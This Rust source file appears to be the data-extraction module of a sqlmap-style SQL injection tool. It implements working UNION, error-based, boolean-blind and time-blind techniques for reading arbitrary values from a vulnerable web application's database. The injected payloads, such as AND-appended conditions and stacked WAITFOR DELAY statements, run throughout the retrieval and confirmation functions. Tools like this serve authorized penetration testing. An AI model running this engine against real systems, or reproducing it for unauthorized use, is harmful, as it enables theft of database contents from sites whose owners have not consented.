//! Data-retrieval engine.
//!
//! Detection (v0.1) proves a parameter is injectable. Extraction (v0.2) turns a
//! confirmed injection point into a primitive that can read the value of an
//! arbitrary SQL *scalar* expression from the back-end, using whichever
//! technique is available — in preference order:
//!
//! 1. **UNION** — reflect the expression into the visible column; one request.
//! 2. **Error-based** — surface the expression inside a DBMS error; one request
//!    (but truncates at ~32 chars on MySQL, so it is only used for short values
//!    unless nothing better is available).
//! 3. **Boolean-blind** — binary-search every character via true/false pages.
//! 4. **Time-blind** — binary-search every character via conditional delays.
//!
//! [`establish`] confirms which strategy works against the target and returns a
//! [`Retriever`]; the enumeration layer then issues high-level reads against it.

use crate::detect::{place_in_scope, Baseline, DetectCtx};
use crate::model::{InjectionPoint, Parameter};
use anyhow::{anyhow, Result};
use futures::future;
use rsmap_http::{PageSignature, Response};
use rsmap_payloads::{
    default_boundaries, dialect::Dialect, generic::union_exprs, Boundary, Dbms, Technique,
};

/// Markers framing a UNION-surfaced value so it can be sliced out of the
/// page. Quote-free literal forms are built per-dialect (see
/// `Dialect::string_literal`), not hardcoded, since a bare `0x...` is MySQL/
/// MSSQL-only syntax elsewhere.
const MARK_PRE: &str = "qQrSmp";
const MARK_POST: &str = "pMsRqQ";

/// Largest string length the blind engine will read (bounds request count).
const MAX_BLIND_LEN: usize = 4096;

/// Byte values 0..=255 ordered by expected descending frequency in typical
/// extracted text — mostly SQL identifiers and dumped column values: lowercase
/// letters by English-text frequency (identifiers/words are overwhelmingly
/// lowercase), then digits/underscore/space/common punctuation (common in
/// names like `user_id` and in data), then uppercase, then everything else.
///
/// [`Retriever::blind_char_code`] bisects this order with `IN (...)` tests
/// instead of numeric `>` comparisons. On the time-blind oracle a *true*
/// answer costs a whole `time_sec` delay and *false* is nearly free; framing
/// each step as "is it in the *less* likely half" makes the common,
/// expected-case answer the cheap one instead of a coin flip, while keeping
/// the same worst case (≤8 steps for 256 candidates) as plain bisection.
/// shortcut: Latin-1 only; multibyte/UTF-8 values read wrong. Upgrade when
/// extracting non-Latin-1 data (widen the search and decode per-codepoint).
fn frequency_order() -> Vec<u8> {
    const COMMON: &str = "etaoinshrdlcumwfgypbvkjxqz0123456789_ .,-:/@ETAOINSHRDLCUMWFGYPBVKJXQZ";
    let mut seen = [false; 256];
    let mut order = Vec::with_capacity(256);
    for b in COMMON.bytes() {
        if !seen[b as usize] {
            seen[b as usize] = true;
            order.push(b);
        }
    }
    for b in 0u32..=255 {
        if !seen[b as usize] {
            order.push(b as u8);
        }
    }
    order
}

/// How a confirmed point yields data.
#[derive(Debug, Clone)]
pub enum Strategy {
    /// A `UNION ALL SELECT` with `cols` columns, value placed at `pos`.
    Union { cols: usize, pos: usize },
    /// Error-based: surface the value inside a DBMS error; may truncate long
    /// values. Payloads are per-DBMS (see [`Dialect::error_payloads`]).
    ErrorBased,
    /// Boolean-blind, with page signatures of a known-true and known-false
    /// probe captured at establish time to classify later probes.
    Boolean {
        true_sig: PageSignature,
        false_sig: PageSignature,
    },
    /// Time-blind: a probe counts as "true" when it delays past `threshold_ms`.
    /// `stacked` is set on back-ends with no inline conditional-sleep
    /// expression (MSSQL): the probe terminates the original statement and
    /// appends a new one (`;IF (cond) WAITFOR DELAY ...`) via
    /// [`Dialect::stacked_cond_sleep`] instead of an `AND`-appended condition.
    Time { threshold_ms: u128, stacked: bool },
}

impl Strategy {
    pub fn label(&self) -> &'static str {
        match self {
            Strategy::Union { .. } => "UNION query",
            Strategy::ErrorBased => "error-based",
            Strategy::Boolean { .. } => "boolean-based blind",
            Strategy::Time { .. } => "time-based blind",
        }
    }
}

/// A reusable reader bound to one injection point and strategy.
pub struct Retriever<'a> {
    ctx: &'a DetectCtx,
    param: Parameter,
    boundary: &'static Boundary,
    strategy: Strategy,
    dialect: Dialect,
    pub dbms: Dbms,
}

impl<'a> Retriever<'a> {
    pub fn dialect(&self) -> &Dialect {
        &self.dialect
    }

    pub fn strategy(&self) -> &Strategy {
        &self.strategy
    }

    /// Read the value of a SQL scalar expression, or `None` if it is NULL/empty
    /// or could not be surfaced.
    pub async fn retrieve_string(&self, expr: &str) -> Result<Option<String>> {
        match &self.strategy {
            Strategy::Union { cols, pos } => self.retrieve_union(expr, *cols, *pos).await,
            Strategy::ErrorBased => self.retrieve_error(expr).await,
            Strategy::Boolean { .. } | Strategy::Time { .. } => self.retrieve_blind(expr).await,
        }
    }

    /// Read a value expected to be a non-negative integer (row counts). A NULL
    /// or empty read is a genuine zero; a non-empty value that is not a number
    /// means the channel returned garbage, which is surfaced as an error rather
    /// than masked as "0 rows".
    pub async fn retrieve_count(&self, expr: &str) -> Result<usize> {
        match self.retrieve_string(expr).await? {
            Some(s) => {
                let t = s.trim();
                if t.is_empty() {
                    Ok(0)
                } else {
                    t.parse::<usize>()
                        .map_err(|_| anyhow!("expected a numeric count but read {t:?}"))
                }
            }
            None => Ok(0),
        }
    }

    // ---- UNION -----------------------------------------------------------

    async fn retrieve_union(&self, expr: &str, cols: usize, pos: usize) -> Result<Option<String>> {
        // Concat(pre, value, post) so the slice is unambiguous even when the
        // value is empty or embedded in surrounding markup. Markers and the
        // concat form must go through the dialect: a hardcoded MySQL-style
        // `0x...` literal is misread as PostgreSQL 16+'s hex *integer*
        // literal (not a byte string) — silently wrong, not an error — and a
        // 3-argument `CONCAT` is invalid on Oracle (2-arg only). Found live
        // against a real PostgreSQL 16 target.
        let pre = self.dialect.string_literal(MARK_PRE);
        let post = self.dialect.string_literal(MARK_POST);
        let value_expr = format!("({expr})");
        let wrapped = self.dialect.concat(&[&pre, &value_expr, &post]);
        let payload = union_exprs(cols, pos, &wrapped);
        let value = self.ctx.inject(&self.param, self.boundary, &payload);
        let resp = self.ctx.request(&self.param, &value).await?;
        Ok(slice_between(&resp.body, MARK_PRE, MARK_POST))
    }

    // ---- error-based -----------------------------------------------------

    async fn retrieve_error(&self, expr: &str) -> Result<Option<String>> {
        // Per-DBMS payloads wrap the expression with 0x7e ('~').
        for payload in self.dialect.error_payloads(expr) {
            let value = self.ctx.inject(&self.param, self.boundary, &payload);
            let resp = self.ctx.request(&self.param, &value).await?;
            if let Some(v) = self.dialect.parse_error_value(&resp.body) {
                return Ok(Some(v));
            }
        }
        Ok(None)
    }

    // ---- blind (boolean / time) -----------------------------------------

    async fn retrieve_blind(&self, expr: &str) -> Result<Option<String>> {
        let len = self.blind_length(expr).await?;
        if len == 0 {
            return Ok(Some(String::new()));
        }
        // Every position's search is independent of every other's, so run
        // them concurrently: `--threads` already bounds how many requests the
        // engine lets in flight at once (default 1, so this is a no-op
        // there), but until now extraction never issued more than one
        // request at a time to let that flag do anything.
        let codes = future::join_all((1..=len).map(|pos| self.blind_char_code(expr, pos))).await;
        let mut out = String::with_capacity(len);
        for code in codes {
            let code = code?;
            if code == 0 {
                break; // treat a 0 byte as end-of-string
            }
            out.push(char::from_u32(code).unwrap_or('?'));
        }
        Ok(Some(out))
    }

    /// Binary-search `LENGTH(expr)`.
    ///
    /// Asks `len<=bound` rather than `len>bound`: on the time-blind oracle a
    /// *true* answer costs a whole `time_sec` delay and *false* is nearly
    /// free, so for the common case (a short value) growing the bound with
    /// `>` pays a delay on every doubling step while it's still exceeded;
    /// asking `<=` instead means every doubling before the one that finally
    /// contains the value is the cheap, free answer, and only the single
    /// step that first contains it costs a delay. Harmless on boolean-blind,
    /// where every `eval_cond` costs one request regardless of its answer.
    async fn blind_length(&self, expr: &str) -> Result<usize> {
        let len_expr = self.dialect.length(expr);
        let mut lo = 0usize;
        let mut hi = 1usize;
        while !self.eval_cond(&format!("{len_expr}<={hi}")).await? {
            lo = hi;
            hi = hi.saturating_mul(2);
            if hi >= MAX_BLIND_LEN {
                hi = MAX_BLIND_LEN;
                break;
            }
        }
        while lo < hi {
            let mid = lo + (hi - lo) / 2;
            if self.eval_cond(&format!("{len_expr}<={mid}")).await? {
                hi = mid;
            } else {
                lo = mid + 1;
            }
        }
        Ok(lo)
    }

    /// Find the character code at 1-based `pos` by repeatedly halving a
    /// candidate set ordered by [`frequency_order`], via an `IN (...)`
    /// membership test, rather than numeric bisection. See that function's
    /// doc comment for why this is the same worst case but a much cheaper
    /// expected case on the time-blind oracle.
    async fn blind_char_code(&self, expr: &str, pos: usize) -> Result<u32> {
        let ch_expr = self.dialect.char_code_at(expr, pos);
        let mut cands = frequency_order();
        while cands.len() > 1 {
            let mid = cands.len() / 2;
            let unlikely = cands.split_off(mid);
            let list = unlikely
                .iter()
                .map(u8::to_string)
                .collect::<Vec<_>>()
                .join(",");
            if self.eval_cond(&format!("{ch_expr} IN ({list})")).await? {
                cands = unlikely;
            }
        }
        Ok(cands[0] as u32)
    }

    /// Evaluate a boolean SQL condition through the live point.
    async fn eval_cond(&self, cond: &str) -> Result<bool> {
        match &self.strategy {
            Strategy::Boolean {
                true_sig,
                false_sig,
            } => {
                let payload = format!(" AND ({cond})");
                let value = self.ctx.inject(&self.param, self.boundary, &payload);
                let resp = self.ctx.request(&self.param, &value).await?;
                Ok(self.classify_true(&resp, true_sig, false_sig))
            }
            Strategy::Time {
                threshold_ms,
                stacked,
            } => {
                let secs = self.ctx.time_sec.max(1);
                let payload = if *stacked {
                    let sleeper = self
                        .dialect
                        .stacked_cond_sleep(cond, secs)
                        .expect("a stacked time strategy implies a stacked sleep template");
                    format!(";{sleeper}")
                } else {
                    format!(" AND {}", self.dialect.cond_sleep(cond, secs))
                };
                let value = self.ctx.inject(&self.param, self.boundary, &payload);
                // One retry: a target's own conditional-sleep implementation
                // can occasionally under-deliver a multi-second delay by a
                // wide margin (found live: SQL Server's `WAITFOR DELAY`
                // itself — not this codebase, nor the pymssql/HTTP layer in
                // front of it — undershot a 5s request by up to ~20% under
                // container CPU scheduling, confirmed with Microsoft's own
                // `sqlcmd`), which would otherwise misread a true condition
                // as false and corrupt the extracted byte. Treat as true if
                // *either* attempt crosses the threshold.
                let resp = self.ctx.request(&self.param, &value).await?;
                if resp.elapsed.as_millis() >= *threshold_ms {
                    return Ok(true);
                }
                let resp2 = self.ctx.request(&self.param, &value).await?;
                Ok(resp2.elapsed.as_millis() >= *threshold_ms)
            }
            _ => Err(anyhow!("eval_cond is only valid for blind strategies")),
        }
    }

    /// Classify a boolean-blind response as true or false.
    fn classify_true(
        &self,
        resp: &Response,
        true_sig: &PageSignature,
        false_sig: &PageSignature,
    ) -> bool {
        if self.ctx.match_opts.is_active() {
            return self.ctx.match_opts.page_is_true(resp);
        }
        let sig = PageSignature::from_response(resp);
        sig.ratio(true_sig) >= sig.ratio(false_sig)
    }
}

/// Extract text strictly between the first `pre` and the following `post`.
fn slice_between(body: &str, pre: &str, post: &str) -> Option<String> {
    let start = body.find(pre)? + pre.len();
    let rest = &body[start..];
    let end = rest.find(post)?;
    Some(rest[..end].to_string())
}

/// Confirm a working extraction strategy against the target and build a
/// [`Retriever`]. When `hint` names a point detection already confirmed, that
/// point is re-confirmed first, skipping the full parameter/boundary scan;
/// otherwise every in-scope parameter and boundary is tried. Returns `None` if
/// none can be established.
pub async fn establish<'a>(
    ctx: &'a DetectCtx,
    hint: Option<&InjectionPoint>,
) -> Result<Option<Retriever<'a>>> {
    let baseline = Baseline::capture(ctx).await?;

    // Fast path: re-confirm the point detection already found.
    if let Some(ip) = hint {
        if let (Some(param), Some(boundary)) = (
            ctx.target
                .params
                .iter()
                .find(|p| p.place == ip.place && p.name == ip.parameter),
            default_boundaries().iter().find(|b| b.label == ip.boundary),
        ) {
            if let Some(r) = try_point(ctx, param, boundary, &baseline, Some(ip)).await? {
                return Ok(Some(r));
            }
        }
    }

    // Full scan, restricted to parameters in scope for the configured level
    // (matching detection, so enumeration never probes a place detection skips).
    for param in ctx
        .target
        .params
        .iter()
        .filter(|p| place_in_scope(p.place, ctx.level))
    {
        for boundary in ctx.boundaries() {
            if let Some(r) = try_point(ctx, param, boundary, &baseline, None).await? {
                return Ok(Some(r));
            }
        }
    }
    Ok(None)
}

/// Try to establish a retriever at one (param, boundary), in read-speed order
/// (UNION, boolean, error, time), limited to the techniques the context enables.
/// `hint`, when it names this exact point already confirmed by detection, lets
/// time-blind skip re-confirming the delay: detection just paid two full
/// `time_sec` round trips to prove it reproducibly stalls here, so redoing
/// that in `confirm_time` would silently double it for zero new information.
async fn try_point<'a>(
    ctx: &'a DetectCtx,
    param: &Parameter,
    boundary: &'static Boundary,
    baseline: &Baseline,
    hint: Option<&InjectionPoint>,
) -> Result<Option<Retriever<'a>>> {
    let wants = |t: Technique| ctx.techniques.contains(&t);

    // DBMS for this point (forced, passive, or active probe covering MySQL,
    // PostgreSQL, MSSQL, Oracle, SQLite); default to MySQL's dialect only
    // when none of those identify it (e.g. DB2/Firebird/Sybase, or an app
    // that surfaces no distinguishing error text at all).
    let dbms = crate::fingerprint::detect_dbms(ctx, param, boundary, baseline)
        .await?
        .or(ctx.forced_dbms)
        .unwrap_or(Dbms::MySql);
    let dialect = Dialect::for_dbms(dbms);

    if wants(Technique::Union) {
        if let Some((cols, pos)) = find_union(ctx, param, boundary, baseline).await? {
            return Ok(Some(Retriever {
                ctx,
                param: param.clone(),
                boundary,
                strategy: Strategy::Union { cols, pos },
                dialect,
                dbms,
            }));
        }
    }

    if wants(Technique::BooleanBlind) {
        if let Some((true_sig, false_sig)) = confirm_boolean(ctx, param, boundary, baseline).await?
        {
            return Ok(Some(Retriever {
                ctx,
                param: param.clone(),
                boundary,
                strategy: Strategy::Boolean {
                    true_sig,
                    false_sig,
                },
                dialect,
                dbms,
            }));
        }
    }

    if wants(Technique::Error) && confirm_error(ctx, param, boundary, baseline, &dialect).await? {
        return Ok(Some(Retriever {
            ctx,
            param: param.clone(),
            boundary,
            strategy: Strategy::ErrorBased,
            dialect,
            dbms,
        }));
    }

    if wants(Technique::TimeBlind) {
        let already_confirmed = matches!(
            hint,
            Some(h) if h.technique == Technique::TimeBlind && h.dbms == Some(dbms)
        );
        let confirmed = if already_confirmed {
            let secs = ctx.time_sec.max(1);
            Some((
                (secs as u128) * 1000 * 9 / 10,
                dialect.stacked_cond_sleep("1=1", secs).is_some(),
            ))
        } else {
            confirm_time(ctx, param, boundary, baseline, &dialect).await?
        };
        if let Some((threshold_ms, stacked)) = confirmed {
            return Ok(Some(Retriever {
                ctx,
                param: param.clone(),
                boundary,
                strategy: Strategy::Time {
                    threshold_ms,
                    stacked,
                },
                dialect,
                dbms,
            }));
        }
    }

    Ok(None)
}

/// Find a UNION column count and reflecting position for this point.
async fn find_union(
    ctx: &DetectCtx,
    param: &Parameter,
    boundary: &Boundary,
    baseline: &Baseline,
) -> Result<Option<(usize, usize)>> {
    use rand::Rng;
    for cols in 1..=ctx.union_cols_max {
        for pos in 0..cols {
            let mk = format!("rSmAp{:08x}", rand::thread_rng().gen::<u32>());
            // Reuse the literal-marker UNION probe from detection.
            let payload = rsmap_payloads::generic::union_nulls(cols, Some(pos), &mk);
            let value = ctx.inject(param, boundary, &payload);
            let resp = ctx.request(param, &value).await?;
            // Must look like a real result, not the marker merely echoed
            // inside a DB error (see `marker_reflected`'s doc comment) —
            // found live: a wrong column position otherwise locks in and
            // every later retrieval through it silently returns nothing.
            if crate::techniques::marker_reflected(&resp, &mk, baseline) {
                return Ok(Some((cols, pos)));
            }
        }
    }
    Ok(None)
}

/// Confirm boolean-blind at this point; return the true/false reference sigs.
async fn confirm_boolean(
    ctx: &DetectCtx,
    param: &Parameter,
    boundary: &Boundary,
    baseline: &Baseline,
) -> Result<Option<(PageSignature, PageSignature)>> {
    let tv = ctx.inject(param, boundary, " AND 1=1");
    let fv = ctx.inject(param, boundary, " AND 1=2");
    let tr = ctx.request(param, &tv).await?;
    let fr = ctx.request(param, &fv).await?;
    if crate::techniques::evaluate_pair(ctx, baseline, &tr, &fr).is_some() {
        Ok(Some((
            PageSignature::from_response(&tr),
            PageSignature::from_response(&fr),
        )))
    } else {
        Ok(None)
    }
}

/// Confirm MySQL error-based retrieval is possible at this point.
async fn confirm_error(
    ctx: &DetectCtx,
    param: &Parameter,
    boundary: &Boundary,
    baseline: &Baseline,
    dialect: &Dialect,
) -> Result<bool> {
    // Require the probe to actually leak a value through
    // `dialect.parse_error_value` — the exact mechanism `retrieve_error`
    // uses — not merely that some known DBMS error signature appears.
    // Found live: a wrong boundary (e.g. a single-quote boundary against an
    // unquoted-numeric context) throws an unrelated syntax error that still
    // matches a known signature, "confirming" error-based at a boundary
    // where it can't actually extract anything — every later retrieval
    // through it then returns garbage or nothing.
    let payloads = dialect.error_payloads(&dialect.banner());
    if payloads.is_empty() {
        return Ok(false);
    }
    let baseline_leak = dialect.parse_error_value(&baseline.response.body);
    for payload in payloads {
        let value = ctx.inject(param, boundary, &payload);
        let resp = ctx.request(param, &value).await?;
        if let Some(leaked) = dialect.parse_error_value(&resp.body) {
            if Some(leaked) != baseline_leak {
                return Ok(true);
            }
        }
    }
    Ok(false)
}

/// Confirm time-blind at this point; return the delay threshold in ms.
/// Confirm time-blind at this point; return `(threshold_ms, stacked)` on
/// success. `stacked` tells the retriever to frame later probes as a stacked
/// statement (see [`Strategy::Time`]) rather than an `AND`-appended condition.
async fn confirm_time(
    ctx: &DetectCtx,
    param: &Parameter,
    boundary: &Boundary,
    baseline: &Baseline,
    dialect: &Dialect,
) -> Result<Option<(u128, bool)>> {
    let secs = ctx.time_sec.max(1);
    let threshold_ms = (secs as u128) * 1000 * 9 / 10; // 0.9 * delay
    if baseline.response.elapsed.as_millis() >= threshold_ms {
        return Ok(None);
    }

    // Back-ends with no inline conditional sleep (MSSQL) use a stacked
    // WAITFOR statement instead of an AND-appended condition.
    let (payload, stacked) = match dialect.stacked_cond_sleep("1=1", secs) {
        Some(sleeper) => (format!(";{sleeper}"), true),
        None => (format!(" AND {}", dialect.cond_sleep("1=1", secs)), false),
    };

    let value = ctx.inject(param, boundary, &payload);
    let r1 = ctx.request(param, &value).await?;
    if r1.elapsed.as_millis() < threshold_ms {
        return Ok(None);
    }
    let r2 = ctx.request(param, &value).await?;
    if r2.elapsed.as_millis() < threshold_ms {
        return Ok(None);
    }
    Ok(Some((threshold_ms, stacked)))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn slice_between_extracts_value() {
        let body = format!("<p>noise {MARK_PRE}shop{MARK_POST} more</p>");
        assert_eq!(
            slice_between(&body, MARK_PRE, MARK_POST),
            Some("shop".into())
        );
        assert_eq!(slice_between("no markers", MARK_PRE, MARK_POST), None);
    }
}
